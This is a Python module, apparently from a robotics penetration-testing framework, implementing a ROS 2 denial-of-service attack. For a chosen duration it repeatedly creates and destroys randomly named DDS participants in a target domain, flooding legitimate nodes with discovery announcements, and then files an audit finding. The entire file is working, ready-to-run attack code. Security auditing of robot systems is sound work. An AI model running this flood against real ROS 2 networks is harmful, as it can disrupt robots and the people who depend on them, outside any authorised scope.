"""
Structured ROS 2 DoS module.

Participant Flood: repeatedly creates and destroys DDS participants (rclpy nodes),
forcing all legitimate participants to process SPDP announcements
(Simple Participant Discovery Protocol).

No Scapy strategy is used in this module (unlike `ros2_dds_probe`, which
uses Scapy for passive sniffing): flooding participants is the only technique
implemented here.
"""
from __future__ import annotations

import os
import random
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
)


def _dds_port(domain_id: int) -> int:
    return 7400 + 250 * domain_id


class ROS2DosModule(AttackModule):
    MODULE_NAME = "ros2_dos"
    ROS_VERSION = "2"
    PHASE = "post"
    DEFAULT_DURATION = 20
    DESCRIPTION = "Structured DoS: saturate the DDS discovery mechanism through participant flooding."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        pass

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy

        os.environ["ROS_DOMAIN_ID"] = str(params.ros_domain_id)
        target_port = _dds_port(params.ros_domain_id)

        self.log.info(
            f"Starting ROS 2 participant flood — domain_id={params.ros_domain_id}, "
            f"DDS port={target_port}, duration={params.duration_seconds}s"
        )

        flood_count = 0
        errors = 0
        start = time.time()
        end_time = start + params.duration_seconds
        last_pct = -5

        while time.time() < end_time:
            elapsed = time.time() - start
            pct = int(100 * elapsed / max(params.duration_seconds, 1))
            if pct - last_pct >= 5:
                self.log.progress(elapsed / params.duration_seconds, f"DoS · {flood_count} participants")
                last_pct = pct
            try:
                rclpy.init(args=None)
                # Create a node with a random name to generate a new DDS participant
                node_name = f"rosario_flood_{random.randint(0, 0xFFFF):04x}"
                node = rclpy.create_node(node_name)
                # Brief pause for the SPDP announcement to propagate
                time.sleep(0.02)
                node.destroy_node()
                rclpy.shutdown()
                flood_count += 1
                if flood_count % 10 == 0:
                    self.log.info(f"Participants created: {flood_count} | Errors: {errors}")
            except Exception:
                errors += 1
                try:
                    rclpy.shutdown()
                except Exception:
                    pass

        self.log.success(
            f"DoS complete: {flood_count} DDS participants generated, {errors} errors"
        )

        # Effect accuracy: the module GENERATES discovery churn (a real attack action),
        # but does NOT measure target degradation (that would require a latency baseline on
        # the victim). Without created participants, no attack occurred.
        ran = flood_count > 0
        severity = Severity.HIGH if ran else Severity.INFO
        findings = [
            Finding(
                title=("DDS discovery load generated (target impact not measured)"
                       if ran else "Participant flood had no effect"),
                description=(f"Generated {flood_count} DDS participants in {params.duration_seconds}s "
                             f"in domain_id={params.ros_domain_id}, forcing legitimate nodes to process "
                             f"SPDP announcements. Actual target degradation is not measured by this module."
                             if ran else
                             f"No DDS participants were created ({errors} errors): the flood did not run."),
                evidence=f"Participants generated: {flood_count} | Errors: {errors} | DDS port: {target_port}",
                severity=severity,
                confidence="potential",  # generates load, but target degradation is not measured
            )
        ]
        self.log.progress(1.0, "finished")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"DDS DoS: {flood_count} participants generated in {params.duration_seconds}s "
                    f"(target impact not measured)",
            findings=findings,
            success=ran,
        )
